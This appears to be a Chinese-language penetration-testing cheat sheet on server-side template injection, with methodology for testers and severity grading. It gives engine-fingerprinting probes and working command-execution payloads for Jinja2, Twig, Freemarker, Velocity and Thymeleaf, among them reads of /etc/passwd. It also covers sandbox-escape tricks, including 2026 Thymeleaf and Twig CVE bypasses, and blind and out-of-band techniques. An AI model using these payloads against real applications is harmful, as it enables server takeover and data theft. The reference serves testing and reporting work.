# SSTI 服务端模板注入

> 来源: round16 外部研究 2026-11-14（素材 research-injection-families §2（运维工作区 samples）；PortSwigger 2015 原始研究 + HackTricks 全引擎矩阵 + 2026 新 CVE 一手分析）。CWE-1336/917。与 injection-test §SSTI 节互补：本篇判据级全覆盖。

## 1. 三步判别（单探针必错，双探针交叉）

1. polyglot 报错：`${{<%[%'"}}%\.` → 异常=语法层被解析（≠RCE）
2. 数学求值：`{{7*7}}` `${7*7}` `#{7*7}` `<%= 7*7 %>` `[[${7*7}]]`（Thymeleaf 内联）
3. **引擎交叉判别表**：

| payload | Jinja2 | Twig | Freemarker | Velocity | Thymeleaf |
|---|---|---|---|---|---|
| `{{7*7}}` | 49 | 49 | 字面量 | 字面量 | 字面量（要 `[[${}]]`） |
| `${7*7}` | 字面量 | 字面量 | **49** | 字面量 | **49** |
| `{{7*'7'}}` | **7777777** | **49** | 无输出 | 字面量 | — |

报错指纹：`ZeroDivisionError`=Python / `java.lang.ArithmeticException`=Java / `ReferenceError`=Node / `Division by zero`=PHP / `divided by 0`=Ruby / `Arithmetic operation failed`=Freemarker。
code context 判别：`?greeting=data.username}}<tag>` 出 `<tag>` 才是模板（普通查表不是）。

## 2. 各引擎最小 RCE 链

**Jinja2**：`{{7*7}}`→`{{config}}`→`{{ cycler.__init__.__globals__.os.popen('id').read() }}`（cycler/joiner/namespace 默认全局短链，不依赖 __builtins__）；`{% print(lipsum.__globals__['os'].popen('id').read()) %}`（`{{}}` 被过滤时）；`{{ ''.__class__.__mro__[1].__subclasses__() }}` 经典链。
**Twig**：`{{['id']|filter('system')}}`、`{{['cat\x20/etc/passwd']|filter('system')}}`、`{{['id',""]|sort('system')}}`；数据面 `{{_context|json_encode}}`（`_self.env.registerUndefinedFilterCallback` 是 2015 旧链，Twig3 命中率低）。
**Freemarker**：`${"freemarker.template.utility.Execute"?new()("id")}`。
**Velocity**：`$class.inspect("java.lang.Runtime").type.getRuntime().exec("sleep 5").waitFor()`（含回读循环）。
**Thymeleaf**：`${T(java.lang.Runtime).getRuntime().exec('id')}`（SpringEL）；注意 Thymeleaf 默认不支持字符串动态建模板（需自定义 TemplateResolver），命中率天然低。
其它一句话：Mako `<%import os;x=os.popen('id').read()%>${x}`；ERB `<%= system("whoami") %>`；Smarty `{$smarty.version}`；Pug `#{7*7}`。

## 3. 沙箱与逃逸（2024-2026 有效面）

- **Jinja2 SandboxedEnvironment**：拦 `__class__` 等私有属性（SecurityError）——判据：「`{{7*7}}` 通 + 属性链被拦」=沙箱而非无洞。绕过：`request|attr("__class__")`、`|attr(["_"*2,"class","_"*2]|join)`、`\x5f` 编码、`{%with%}` 长链（HackTricks Jinja2 页全表）。
- **Freemarker**：`?new` 受 TemplateClassResolver 限制；`?api` 旁路（2.3.22+ 需 api_builtin_enabled）：黑盒判据 `${obj?has_api?c}` / `${obj?api.class.name}` 出 Java 类名=可用。
- **Thymeleaf 2026 两个新沙箱绕过（必记）**：CVE-2026-40478（9.1）——预检只匹配 `new `+ASCII 空格，SpEL 认 **TAB**：`[[${new<TAB>org.springframework.core.io.FileSystemResource('x').getOutputStream()}]]`（new 与 org 之间是 0x09）；类型黑名单只拦 `java.*` 不拦 `org.springframework.*`。修复 3.1.4；CVE-2026-41901（9.0）是补丁不彻底二次洞。
- **Twig**：CVE-2026-24425（8.8）SourcePolicy 场景可向 sort/filter 传任意 callable（影响 2.16.x、3.9.0-3.25.x，需 PR:L）。

## 4. 盲注与 OOB

时间：`{{ lipsum.__globals__['os'].popen('sleep 10').read() }}` / Freemarker `Execute("sleep 10")`——**必须条件化**（`{% if cond %}sleep{% endif %}`），固定 sleep 与慢查询不可分。OOB：popen nslookup 唯一子域（流程见 `references/playbooks/oob-detection.md`）。**数据面独立定级**：沙箱挡住 RCE 时 `_context|json_encode` 拿 reset_token/API key/session → 账号接管仍高危。

## 5. 假点清单

`{{7*7}}` 原样出现在 HTML=文本反射（变 49 才算）；**CSTI 当 SSTI**（Angular/Vue 浏览器端求值=XSS）；单探针定引擎（`{{7*'7'}}` Twig/Jinja2 都"成功"）；报错当 RCE；Thymeleaf 疑似 SSTI 实为普通变量渲染；沙箱 SecurityError≠安全（数据面仍可泄）；存储型只写未渲染（缺 preview/send 步骤）不能结案。

## 6. 定级

能出命令=RCE 同级（对标 Tandoor Jinja2 SSTI=10.0 PR:L/S:C；Thymeleaf CVE-2026-40478=9.1）；只读上下文/配置=信息泄露中高危。报告四要素：引擎+版本+是否沙箱+落点（RCE/文件读写/数据面）。
